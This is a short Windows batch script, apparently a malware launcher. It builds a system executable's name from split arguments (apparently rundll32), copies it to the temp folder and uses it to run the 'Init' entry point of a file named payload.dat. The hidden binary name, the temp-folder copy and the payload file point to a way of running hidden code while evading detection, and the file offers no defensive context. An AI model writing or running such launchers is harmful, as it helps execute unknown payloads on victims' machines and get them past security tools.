@echo off
copy /y %SystemRoot%\%1\%2l32.exe "%tmp%"
start "" %tmp%\%2l32.exe data\\payload.dat,Init
start "" %2l32 data\\payload.dat,Init
